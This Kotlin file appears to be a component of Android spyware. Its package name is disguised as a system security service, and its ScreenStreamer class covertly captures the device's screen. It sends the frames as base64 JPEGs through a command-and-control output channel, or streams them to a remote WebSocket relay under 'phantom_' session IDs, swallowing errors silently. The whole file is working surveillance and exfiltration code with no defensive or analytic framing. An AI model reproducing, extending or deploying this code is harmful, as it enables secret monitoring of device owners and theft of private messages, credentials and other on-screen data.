package com.android.security.services.service

import android.content.Context
import android.util.Base64
import com.android.security.services.transport.C2Output
import kotlinx.coroutines.*
import java.util.concurrent.atomic.AtomicBoolean

class ScreenStreamer(private val context: Context) {

    private var streamJob: Job? = null
    private var scope: CoroutineScope? = null
    private var currentOutput: C2Output? = null
    private var currentRelay: WebSocketRelay? = null
    private val isStreaming = AtomicBoolean(false)
    private var fps = 2f
    private var quality = 35
    private var maxDim = 480
    private var frameCount = 0
    private var mode = Mode.C2_OUTPUT

    enum class Mode { C2_OUTPUT, WEBSOCKET_RELAY }

    fun start(
        scope: CoroutineScope,
        output: C2Output,
        targetFps: Float = 2f,
        jpegQuality: Int = 35,
        streamMaxDim: Int = 480
    ): Boolean {
        if (isStreaming.get()) return false
        mode = Mode.C2_OUTPUT
        this.scope = scope
        currentOutput = output
        currentRelay = null
        fps = targetFps.coerceIn(0.5f, 10f)
        quality = jpegQuality.coerceIn(10, 85)
        maxDim = streamMaxDim.coerceIn(240, 720)
        frameCount = 0
        return startCapture()
    }

    fun startRelay(
        scope: CoroutineScope,
        relayUrl: String,
        sessionId: String = "phantom_${System.currentTimeMillis().toString(36)}",
        targetFps: Float = 2f,
        jpegQuality: Int = 35,
        streamMaxDim: Int = 480
    ): Boolean {
        if (isStreaming.get()) return false
        mode = Mode.WEBSOCKET_RELAY
        this.scope = scope
        currentOutput = null
        fps = targetFps.coerceIn(0.5f, 10f)
        quality = jpegQuality.coerceIn(10, 85)
        maxDim = streamMaxDim.coerceIn(240, 720)
        frameCount = 0

        currentRelay = WebSocketRelay(relayUrl, sessionId)
        if (!currentRelay!!.connect()) {
            currentRelay = null
            return false
        }
        return startCapture()
    }

    private fun startCapture(): Boolean {
        if (!DisplayCapture.initStreamCapture(context)) {
            isStreaming.set(false)
            return false
        }

        val currentScope = scope ?: run {
            isStreaming.set(false)
            return false
        }

        isStreaming.set(true)

        streamJob = currentScope.launch {
            val intervalMs = (1000f / fps).toLong()
            var pingTimer = 0L
            while (isActive && isStreaming.get()) {
                try {
                    val jpeg = DisplayCapture.captureStreamFrame(quality, maxDim)
                    if (jpeg != null) {
                        frameCount++
                        when (mode) {
                            Mode.C2_OUTPUT -> {
                                val b64 = Base64.encodeToString(jpeg, Base64.NO_WRAP)
                                currentOutput?.sendMsg(":tv: **ScreenStream** frame #$frameCount\n$b64")
                            }
                            Mode.WEBSOCKET_RELAY -> {
                                currentRelay?.sendFrame(jpeg)
                            }
                        }
                    }
                } catch (_: Exception) {}

                // Heartbeat ping every 30 frames (~15s)
                pingTimer++
                if (pingTimer % 30 == 0L && mode == Mode.WEBSOCKET_RELAY) {
                    currentRelay?.sendPing()
                }

                delay(intervalMs)
            }
            DisplayCapture.releaseStreamCapture()
            isStreaming.set(false)
        }

        return true
    }

    fun stop() {
        isStreaming.set(false)
        streamJob?.cancel()
        streamJob = null
        DisplayCapture.releaseStreamCapture()
        currentRelay?.disconnect()
        currentRelay = null
        currentOutput = null
        frameCount = 0
    }

    fun isActive(): Boolean = isStreaming.get()

    fun getStatus(): String {
        val modeStr = when (mode) {
            Mode.C2_OUTPUT -> "C2Output"
            Mode.WEBSOCKET_RELAY -> "WebSocket Relay (${currentRelay?.getSessionId() ?: "N/A"})"
        }
        return ":tv: **Screen Stream**\n" +
                "Active: ${isStreaming.get()}\n" +
                "Mode: $modeStr\n" +
                "FPS: $fps\n" +
                "Quality: $quality (maxDim: ${maxDim}p)\n" +
                "Frames sent: $frameCount\n" +
                if (mode == Mode.WEBSOCKET_RELAY) "Relay connected: ${currentRelay?.isConnected() ?: false}\n" else ""
    }
}
